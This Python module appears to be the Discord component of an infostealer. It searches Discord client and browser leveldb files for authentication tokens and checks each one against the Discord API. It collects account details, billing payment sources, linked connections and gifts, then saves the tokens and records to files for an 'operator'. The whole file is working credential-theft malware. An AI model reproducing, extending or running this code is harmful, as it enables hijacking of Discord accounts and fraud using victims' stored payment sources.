"""Discord tokens: extraction, validation, account/billing enrichment.

The token itself is the credential; the API call is only there to drop dead
tokens and to add context (mail, phone, nitro, billing) for the operator.
"""

import json
import re
import time
from pathlib import Path

import requests

from .util import APPDATA, HOME, LOCALAPPDATA, log, safe

API = "https://discord.com/api/v9"

TOKEN_RE = re.compile(
    r"(mfa\.[\w-]{84}|[\w-]{24,28}\.[\w-]{6}\.[\w-]{27,40})"
)

APP_DIRS = [
    APPDATA / "discord",
    APPDATA / "discordcanary",
    APPDATA / "discordptb",
    APPDATA / "Lightcord",
    LOCALAPPDATA / "Discord",
    HOME / ".config/discord",
    HOME / ".config/discordcanary",
]

BROWSER_DIRS = [
    LOCALAPPDATA / "Google/Chrome/User Data",
    LOCALAPPDATA / "Google/Chrome Beta/User Data",
    LOCALAPPDATA / "Microsoft/Edge/User Data",
    LOCALAPPDATA / "BraveSoftware/Brave-Browser/User Data",
    APPDATA / "Opera Software/Opera Stable",
    APPDATA / "Opera Software/Opera GX Stable",
    LOCALAPPDATA / "Vivaldi/User Data",
    LOCALAPPDATA / "Yandex/YandexBrowser/User Data",
]


def _leveldb_dirs():
    for base in APP_DIRS:
        for candidate in base.glob("**/leveldb"):
            if candidate.is_dir():
                yield candidate
    for user_data in BROWSER_DIRS:
        for candidate in user_data.glob("**/Local Storage/leveldb"):
            if candidate.is_dir():
                yield candidate
    yield from (HOME / ".config/BraveSoftware/Brave-Browser/Default/Local Storage/leveldb",
                HOME / ".config/google-chrome/Default/Local Storage/leveldb")


def find_tokens():
    seen = set()
    for directory in _leveldb_dirs():
        for name in ("*.ldb", "*.log"):
            for path in directory.glob(name):
                if not safe(path.is_file, label="token path"):
                    continue
                try:
                    text = path.read_text(encoding="utf-8", errors="ignore")
                except OSError:
                    continue
                for match in TOKEN_RE.findall(text):
                    if match not in seen:
                        seen.add(match)
                        yield match


def _api(token, endpoint):
    for attempt in range(3):
        try:
            resp = requests.get(
                API + endpoint,
                headers={"Authorization": token, "User-Agent": "Mozilla/5.0"},
                timeout=10,
            )
        except requests.RequestException as exc:
            log.debug("discord %s: %r", endpoint, exc)
            return None
        if resp.status_code == 429:
            time.sleep(min(float(resp.json().get("retry_after", 2)), 10))
            continue
        if resp.status_code == 401:
            return False
        if resp.ok:
            return resp.json()
        return None
    return None


def _walk(node, prefix=""):
    """Flatten a JSON object into dotted key/value pairs."""
    if isinstance(node, dict):
        for key, value in node.items():
            yield from _walk(value, f"{prefix}{key}.")
    elif isinstance(node, list):
        for index, value in enumerate(node):
            yield from _walk(value, f"{prefix}{index}.")
    elif node not in (None, "", []):
        yield prefix.rstrip("."), node


def enrich(token):
    me = _api(token, "/users/@me")
    if not me:
        return None
    record = {"token": token, "account": dict(_walk(me))}
    billing = _api(token, "/users/@me/billing/payment-sources")
    if billing:
        record["billing"] = [dict(_walk(src)) for src in billing]
    connections = _api(token, "/users/@me/connections")
    if connections:
        record["connections"] = [dict(_walk(conn)) for conn in connections]
    gifts = _api(token, "/users/@me/gifts")
    if gifts:
        record["gifts"] = [dict(_walk(g)) for g in gifts]
    return record


def extract(out_dir: Path):
    records = []
    for token in find_tokens():
        record = safe(enrich, token, label="discord enrich")
        if record:
            records.append(record)
            log.info("discord: %s (%s)", record["account"].get("username"), token[:12])
    if not records:
        return 0
    out_dir.mkdir(parents=True, exist_ok=True)
    (out_dir / "tokens.json").write_text(
        json.dumps(records, indent=2, ensure_ascii=False), encoding="utf-8"
    )
    (out_dir / "tokens.txt").write_text(
        "\n".join(r["token"] for r in records) + "\n", encoding="utf-8"
    )
    return len(records)
